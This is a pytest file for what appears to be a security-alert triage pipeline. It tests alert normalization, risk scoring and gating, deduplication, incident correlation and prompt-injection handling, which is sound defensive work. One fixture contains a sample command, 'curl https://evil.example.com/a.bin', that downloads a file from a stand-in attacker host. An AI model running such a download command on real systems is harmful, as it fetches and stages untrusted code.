from __future__ import annotations

import random
import time

import pytest

from prism.config import Settings
from prism.models import Severity, Stage
from prism.pipeline import guard, score
from prism.pipeline.correlate import Correlator
from prism.pipeline.dedup import Deduper
from prism.pipeline.normalize import normalize
from prism.pipeline.runner import Pipeline
from prism.sources import scenarios
from prism.store import Store


@pytest.fixture
def pipe():
    s = Settings(provider="heuristic", db_path=":memory:", cache_enabled=True)
    return Pipeline(s, Store(":memory:"), lambda t, d: None)


class TestNormalize:
    def test_vendor_dialects_normalize(self):
        for builder, _ in scenarios.SCENARIOS:
            for ev in builder(random.Random(3)):
                a = normalize(ev)
                assert a.source and a.rule_id and a.rule_name
                assert isinstance(a.raw_severity, Severity)

    def test_untrusted_separated_from_telemetry(self):
        a = normalize(scenarios.prompt_injection_alert(random.Random(1))[0])
        assert "command_line" in a.untrusted
        assert "command_line" not in a.fields          # never in the trusted block
        assert a.fields.get("signed") is False          # telemetry preserved

    def test_asset_enrichment_from_inventory(self):
        a = normalize(scenarios.credential_dumping(random.Random(1))[0])
        assert a.asset.criticality == "crown_jewel"
        assert a.asset.environment == "prod"

    def test_iocs_extracted_from_free_text(self):
        a = normalize({"_source": "edr", "detection_id": "X", "title": "t",
                       "command_line": "curl https://evil.example.com/a.bin"})
        assert any(o.type == "url" for o in a.observables)

    def test_fingerprint_is_stable_and_discriminating(self):
        ev = scenarios.credential_dumping(random.Random(1))[0]
        assert normalize(dict(ev)).fingerprint() == normalize(dict(ev)).fingerprint()
        other = dict(ev, device_name="WKS-MKT-2203")
        assert normalize(other).fingerprint() != normalize(ev).fingerprint()


class TestScoring:
    def test_noise_scores_below_gate(self):
        a = normalize(scenarios.noisy_vuln_scanner(random.Random(1))[0])
        ctx = score.gate(score.score(a, 1, 0), a, 25)
        assert not ctx.llm_eligible

    def test_real_threat_scores_above_gate(self):
        for b in (scenarios.credential_dumping, scenarios.ransomware_precursor):
            a = normalize(b(random.Random(1))[0])
            ctx = score.gate(score.score(a, 1, 0), a, 25)
            assert ctx.llm_eligible and ctx.risk_score >= 60

    def test_known_bad_overrides_low_score(self):
        a = normalize({"_source": "siem", "detection_id": "X", "title": "t",
                       "severity": "info", "dest_ip": "45.137.21.9"})
        ctx = score.gate(score.score(a, 1, 0), a, 25)
        assert ctx.bad_observables and ctx.llm_eligible

    def test_duplicates_reduce_score(self):
        a = normalize(scenarios.phishing_click(random.Random(1))[0])
        assert score.score(a, 6, 0).risk_score < score.score(a, 1, 0).risk_score

    def test_score_is_bounded(self):
        a = normalize(scenarios.prompt_injection_alert(random.Random(1))[0])
        assert 0 <= score.score(a, 1, 25).risk_score <= 100


class TestDedup:
    def test_counts_within_window(self):
        d, t = Deduper(60), time.time()
        assert [d.observe("fp", t + i)[0] for i in range(3)] == [1, 2, 3]

    def test_window_expiry(self):
        d, t = Deduper(60), time.time()
        d.observe("fp", t)
        assert d.observe("fp", t + 120)[0] == 1

    def test_prune_releases_memory(self):
        d, t = Deduper(10), time.time()
        d.observe("fp", t)
        d.prune(t + 100)
        assert "fp" not in d._seen


class TestPipeline:
    async def test_processes_every_scenario(self, pipe):
        for builder, _ in scenarios.SCENARIOS:
            for ev in builder(random.Random(5)):
                ea = await pipe.process(normalize(ev))
                assert ea.stage is Stage.PUBLISHED

    async def test_noise_is_gated_without_a_model_call(self, pipe):
        before = pipe.engine.calls
        await pipe.process(normalize(scenarios.noisy_vuln_scanner(random.Random(1))[0]))
        assert pipe.engine.calls == before

    async def test_duplicate_inherits_verdict_without_new_call(self, pipe):
        ev = scenarios.credential_dumping(random.Random(1))[0]
        first = await pipe.process(normalize(dict(ev)))
        calls = pipe.engine.calls
        second = await pipe.process(normalize(dict(ev)))
        assert pipe.engine.calls == calls                  # no extra spend
        assert second.triage.verdict == first.triage.verdict
        assert second.meta.cached and second.meta.cost_usd == 0.0

    async def test_injection_alert_survives_end_to_end(self, pipe):
        ea = await pipe.process(normalize(scenarios.prompt_injection_alert(random.Random(2))[0]))
        assert ea.injection
        assert ea.effective_severity.rank >= Severity.HIGH.rank

    async def test_bad_alert_does_not_crash_worker(self, pipe):
        ea = await pipe.process(normalize({"_source": "x", "detection_id": "1", "title": "t"}))
        assert ea.stage is Stage.PUBLISHED

    async def test_stats_are_coherent(self, pipe):
        for _ in range(6):
            for ev in scenarios.sample(random.Random(9)):
                await pipe.process(normalize(ev))
        st = pipe.stats()
        assert st["processed"] == 6 * len(scenarios.sample(random.Random(9)))
        assert st["calls"] <= st["processed"]              # gating must reduce calls


class TestCorrelation:
    async def test_exfil_chain_becomes_one_incident(self, pipe):
        ids = set()
        for ev in scenarios.exfil_chain(random.Random(4)):
            ea = await pipe.process(normalize(ev))
            if ea.incident_id:
                ids.add(ea.incident_id)
        assert len(ids) == 1, "a three-stage campaign must correlate into one incident"

    async def test_incidents_do_not_grow_without_bound(self, pipe):
        for i in range(40):
            await pipe.process(normalize(scenarios.phishing_click(random.Random(i))[0]))
        assert all(len(i.alert_ids) <= pipe.correlator.max_alerts
                   for i in pipe.correlator.incidents.values())

    def test_low_severity_noise_creates_no_incident(self):
        c = Correlator()
        from prism.models import EnrichedAlert, StaticContext
        a = normalize(scenarios.noisy_vuln_scanner(random.Random(1))[0])
        ea = EnrichedAlert(alert=a, static=StaticContext(risk_score=3))
        assert c.attach(ea) is None
